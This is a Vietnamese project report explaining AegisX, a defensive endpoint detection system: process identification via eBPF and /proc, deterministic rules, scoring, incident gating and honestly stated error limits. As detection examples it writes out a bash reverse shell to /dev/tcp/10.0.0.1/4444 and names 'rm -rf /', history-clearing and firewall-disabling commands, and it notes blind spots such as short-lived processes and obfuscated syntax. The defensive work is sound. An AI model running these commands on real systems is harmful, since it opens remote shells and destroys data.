# AegisX — giải thích cơ chế và sai số (cho buổi báo cáo)

Tài liệu này trả lời đúng ba câu thầy hỏi: (1) làm sao xác định một tiến trình
"đến từ đâu", (2) engine phát hiện hoạt động thế nào, (3) sai số cụ thể khi test.
Mọi khẳng định đều dẫn tới file/dòng trong mã nguồn để kiểm chứng được.

---

## 1. Xác định tiến trình "đến từ đâu" — định danh và nguồn gốc

### 1.1 Một tiến trình được định danh bằng gì

Không dùng mỗi PID, vì PID bị **tái sử dụng**: khi một tiến trình chết, kernel cấp
lại số PID đó cho tiến trình khác. Nếu chỉ dựa vào PID thì hai tiến trình khác nhau
có thể bị coi là một. AegisX định danh một **lần chạy tiến trình (process
incarnation)** bằng một bộ khoá:

```
(device_id, boot_id, pid/tgid, process_start_time_ns)
```

- **device_id** — máy nào (mỗi agent đăng ký một UUID thiết bị).
- **boot_id** — lần khởi động nào của máy (UUID đổi sau mỗi lần reboot), để hai lần
  boot không lẫn vào nhau.
- **pid/tgid** — số hiệu tiến trình (tgid = tiến trình chính, không phải thread con).
- **process_start_time_ns** — **thời điểm tiến trình bắt đầu**, lấy từ kernel. Đây là
  mấu chốt chống tái dùng PID: cùng một PID nhưng hai thời điểm start khác nhau là
  **hai tiến trình khác nhau**.

Schema bắt buộc bộ định danh này phải **có đủ hoặc không có gì** — không chấp nhận
định danh một nửa (`schemas/event.py`, `KernelIdentityData.validate_complete_identity`).
Thêm **parent_tgid** (tiến trình cha) để biết **cây tiến trình / ai sinh ra ai**.

### 1.2 Dữ liệu này lấy ở đâu ra — hai con đường

**(a) Thu ở nhân kernel bằng eBPF (realtime).** Chương trình eBPF
`components/ebpf-helper/bpf/process_lifecycle.bpf.c` gắn vào **ba điểm sự kiện của
kernel**:

- `sched_process_fork` — khi một tiến trình sinh con,
- `sched_process_exec` — khi một tiến trình nạp chương trình mới (chạy một binary),
- `sched_process_exit` — khi tiến trình kết thúc.

Mỗi sự kiện, eBPF đọc thẳng từ `task_struct` của kernel (dòng 55–70):
`tgid`, `process_start_boottime_ns` (thời điểm start), `real_parent→tgid` (cha),
`uid`, tên ngắn `comm`, và với exec là đường dẫn binary. Đây là **quan sát ngay tại
kernel**, không phải đoán từ bên ngoài. Agent gắn thêm `device_id` và `boot_id`
(`apps/agent/.../realtime/normalization.py`). Vì lấy ở kernel nên nó **tức thì và
không phụ thuộc tiến trình còn sống hay đã chết**.

**(b) Chụp ảnh từ `/proc` (snapshot).** Cách thứ hai đọc hệ thống file ảo `/proc`
để lấy `argv` (dòng lệnh đầy đủ) — thứ mà eBPF **không** mang theo. Với mỗi tiến
trình, đọc:
- `/proc/<pid>/cmdline` → dòng lệnh đầy đủ (argv),
- `/proc/<pid>/exe` → đường dẫn thật của binary đang chạy,
- `/proc/<pid>/status` → PPID (cha) và UID,
- `/proc/<pid>/stat` → thời điểm start (chống tái dùng PID như trên).

Đây đúng là cơ chế lệnh `aegisx live` dùng (`apps/api/.../operator/live.py`): khoá
định danh là `(pid, start_time)`, nên mỗi lần chạy tiến trình chỉ được báo một lần
và không lẫn với PID tái dùng.

### 1.3 Chống giả mạo

Tên tiến trình (`argv[0]`) **sửa được** — kẻ tấn công có thể đặt tên bash thành
"nginx". Vì vậy engine so **đường dẫn binary thật** (`/proc/<pid>/exe`, hoặc file
identity từ kernel) với họ của `argv[0]`; không khớp thì **bỏ qua**, không kết luận
theo tên (`detection/rules/command_line.py`, hàm `_evidence`). Nghĩa là không thể
"đổi tên để qua mặt" hoặc "mạo tên để bị báo oan".

### 1.4 Ví dụ cụ thể

Trong lần nghiệm thu thật 14/11, tiến trình bash reverse shell được định danh:
thiết bị `f7ad8ef1-d30d-46a5-869a-b395434d4c76`, **PID 92508**, có thời điểm start
riêng → Event `c52d5380-…`. Nhờ bộ khoá này, Detection và Incident đều **trỏ ngược**
về đúng tiến trình và sự kiện nguồn, kiểm chứng được, không phải "một cảnh báo chung
chung".

---

## 2. Engine phát hiện hoạt động thế nào

### 2.1 Luồng xử lý

```text
Tiến trình thật  ──(eBPF kernel | snapshot /proc)──►  Event (có định danh §1)
      │
      ▼
DetectionEngine: chọn rule theo loại Event  (detection/engine.py)
      │
      ▼
Mỗi DetectionRule.evaluate(Event) — một hàm điều kiện TẤT ĐỊNH, thuần tuý
      │  (khớp → RuleMatch: lý do + ID sự kiện bằng chứng)
      ▼
DetectionResult: rule_id, điểm (score), severity   (detection/types.py)
      │
      ▼
Tính điểm tổng + band severity  (detection/severity.py, behavior_risk.py)
      │
      ▼
Policy thăng cấp (đủ cổng cứng) → Incident OPEN / UNDETERMINED  (services/incident.py)
```

### 2.2 Điểm cốt lõi: rule là luật TẤT ĐỊNH, không phải AI/máy học

Mỗi rule là một **hàm điều kiện rõ ràng** do con người viết, chạy cho ra **cùng kết
quả với cùng đầu vào**, và **giải thích được tại sao khớp**. Không có xác suất, không
có mô hình học máy hộp đen. Rule thuần tuý: không truy cập mạng/CSDL/AI, chỉ đọc
Event (`detection/rules/base.py`).

**Đi qua một rule từ đầu tới cuối — `BASH_SOCKET_SHELL_V1` (reverse shell):**
1. Lấy `argv` của tiến trình từ Event; kiểm tra định danh hợp lệ và binary khớp họ
   `argv[0]` (§1.3).
2. Nếu là shell chạy `-c "<script>"`, **tách script thành các lệnh** theo `;`, `|`,
   `&&`… (có giữ dấu nháy để `";"` trong chuỗi không bị tính là ngắt lệnh).
3. Tìm một lệnh shell có **chuyển hướng stdin/stdout vào một socket** dạng
   `/dev/tcp/host/port` (ví dụ `bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`).
4. Khớp → trả về lý do trung lập + ID Event bằng chứng; **không** sao chép lại argv
   (tránh lộ dữ liệu nhạy cảm). Điểm 90, severity critical.

Tất cả các rule khác cùng khuôn: nhận dạng một **mẫu hành vi cụ thể**, cú pháp lạ/
không hỗ trợ thì **để trống (không khớp)**, không đoán.

### 2.3 Điểm và severity phản ánh mức nguy hiểm

- Mỗi rule có **điểm 0–100**; tín hiệu ngữ cảnh yếu thấp (listener 5, exec /tmp 10),
  hành vi nguy hiểm cao (reverse shell 90–95, xoá đĩa/`rm -rf /` 100).
- **Severity suy ra trực tiếp từ điểm** qua một bảng band duy nhất
  (`detection/severity.py`): 0–9 informational, 10–29 low, 30–59 medium,
  60–79 high, 80–100 critical. Nhờ vậy điểm và nhãn **không bao giờ lệch nhau**.
- Nhiều tín hiệu **không tự cộng dồn thành chắc chắn**: với nhóm hành vi lệnh, lấy
  **điểm cao nhất mỗi chiều (dimension)**, lặp lại cùng loại không làm tăng điểm
  (`behavior_risk.py`). Nghìn lần cùng một match vẫn là một mức.

### 2.4 Khi nào thành "Incident"

Chỉ khi **đủ các cổng cứng** mới tạo Incident (`services/incident.py`,
`incident/behavior_policy.py`): điểm ≥ 80, độ tin cậy cao, định danh/khớp bằng
chứng được kiểm lại, một episode chỉ một lần (chống lặp). Kết quả là
**OPEN / UNDETERMINED** = "ca cần người điều tra", **không** phải kết luận "đây là
mã độc", và **không tự động chặn/kill**. Tín hiệu yếu đơn lẻ (listener, exec /tmp)
**không bao giờ** tự tạo Incident.

---

## 3. Sai số cụ thể khi test — nói thẳng

### 3.1 Điều quan trọng nhất phải nói đúng

**Hiện CHƯA có con số sai số thống kê (precision/recall, tỉ lệ false positive/false
negative) đo trên tập mẫu lớn hay trên mã độc thật.** Nói "sai số X%" lúc này là
**không trung thực** vì chưa có tập dữ liệu gán nhãn đủ lớn và chưa chạy đủ số lần.
Đây là ranh giới dự án tự đặt ra để không thổi phồng.

### 3.2 Những gì ĐÃ kiểm chứng (là "đã xác minh", không phải "tỉ lệ sai số")

- **Test tất định (đơn vị + tích hợp):** mỗi rule có cả ca khớp và ca "song sinh
  lành tính" không được khớp. Lần chạy gần nhất: **API 968 test qua** (18 test tích
  hợp bỏ qua do thiếu PostgreSQL trong phiên này), **launcher 255 qua**; bản nghiệm
  thu trước đó agent 436 qua. Đây kiểm chứng **tính đúng của logic**, không phải tỉ
  lệ bắt mã độc ngoài thực tế.
- **Chạy thật đầu–cuối (14/11):** 2 reverse shell thật (bash, python) → **bắt đúng
  cả 2** (BASH 90+HISTORY 35 → Incident 100; PYTHON 95 → Incident 95); một tiến trình
  `sleep` lành tính → **0 phát hiện, 0 Incident**. Tức trên mẫu nhỏ này: 2/2 đúng,
  0 báo nhầm. **Nhưng n quá nhỏ (2 dương, 1 âm) nên KHÔNG suy ra được tỉ lệ.**

### 3.3 Các NGUỒN sai số đã biết (định tính, trung thực)

1. **Bỏ lỡ do chụp ảnh (false negative / recall gap).** Cách snapshot/`aegisx live`
   quét theo nhịp, nên **tiến trình sống vài mili-giây có thể lọt**. Chúng tôi **đo
   thấy** điều này: lệnh `bash -c 'unset HISTFILE; sleep 2'` bị bash tối ưu `exec`
   thành `sleep` làm mất argv tức thì → không bắt được. Nhịp agent thật (30s) còn
   dễ lọt hơn. (eBPF realtime không bị lỗi này nhưng eBPF **không mang argv** nên
   không nuôi được các rule dòng lệnh — đây là đánh đổi kiến trúc có chủ ý.)
2. **Báo nhầm từ công cụ hợp lệ (false positive).** Rule khớp **mẫu hành vi**, không
   phải bằng chứng ý định. Ví dụ quản trị viên hợp lệ chạy `iptables -P INPUT ACCEPT`
   vẫn khớp `FIREWALL_DISABLE_V1`. Vì vậy kết quả là "ca cần điều tra", không phải
   "là mã độc".
3. **Bỏ sót do né tránh (false negative).** Rule cố ý **hẹp và tất định**: cú pháp
   bị làm rối/che giấu/không hỗ trợ sẽ **không khớp**. Đổi lại độ chính xác cao thì
   mất độ phủ với biến thể tinh vi.

### 3.4 Muốn có SỐ sai số thật thì phải làm gì (đã thiết kế, chưa chạy)

Quy trình đo đã được thiết kế trong `docs/vertical-slice-dropper.md §4`:
simulator sinh hành vi + **"song sinh lành tính"** cho mỗi kịch bản, chạy
**N lần (ví dụ 100/kịch bản)**, tính TP/FN/FP/TN, và dùng **khoảng tin cậy Wilson
95%** cho mỗi tỉ lệ (vì 0/100 **không** bằng "0% chắc chắn" — chặn trên vẫn ~3.7%).
Chỉ sau khi chạy đủ, ghi rõ kernel/hệ file/số lần, mới được công bố recall/FP thật.
Trước đó, con số trung thực là: **đã xác minh logic + một số ca thật, chưa có tỉ lệ
sai số định lượng.**

---

## 4. Tóm tắt một câu cho mỗi ý

- **Tiến trình đến từ đâu:** định danh bằng bộ khoá *thiết bị + lần boot + PID +
  thời điểm start* (chống tái dùng PID) kèm tiến trình cha, thu ở kernel bằng eBPF
  hoặc đọc `/proc`; tên có thể giả nên đối chiếu binary thật.
- **Engine:** các **luật tất định, giải thích được** (không phải AI) nhận dạng mẫu
  hành vi → điểm 0–100 → severity theo band → chỉ đủ cổng cứng mới thành Incident
  "cần điều tra", không tự chặn.
- **Sai số:** **chưa đo được tỉ lệ**; đã xác minh logic (968/255 test qua) và 2/2
  reverse shell thật bắt đúng, benign 0; nguồn sai số đã biết là bỏ lỡ tiến trình
  ngắn, báo nhầm công cụ hợp lệ, và bỏ sót khi bị né tránh; quy trình đo bằng
  simulator + Wilson CI đã thiết kế, chưa chạy.
